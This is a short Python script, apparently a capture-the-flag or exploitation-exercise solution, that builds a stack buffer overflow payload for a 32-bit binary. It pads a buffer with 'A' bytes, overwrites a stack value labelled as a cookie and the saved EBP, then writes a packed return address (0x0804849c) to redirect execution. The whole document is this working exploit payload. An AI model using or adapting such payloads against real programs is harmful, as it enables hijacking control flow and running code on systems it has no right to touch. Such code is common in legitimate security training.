from struct import pack

ret_addr = 0x0804849c

output = "A" * 10   # llena buf
output += "BBBB"    # cookie
output += "CCCC"    # ebp
output += pack("<I", ret_addr)  # return address

print(output)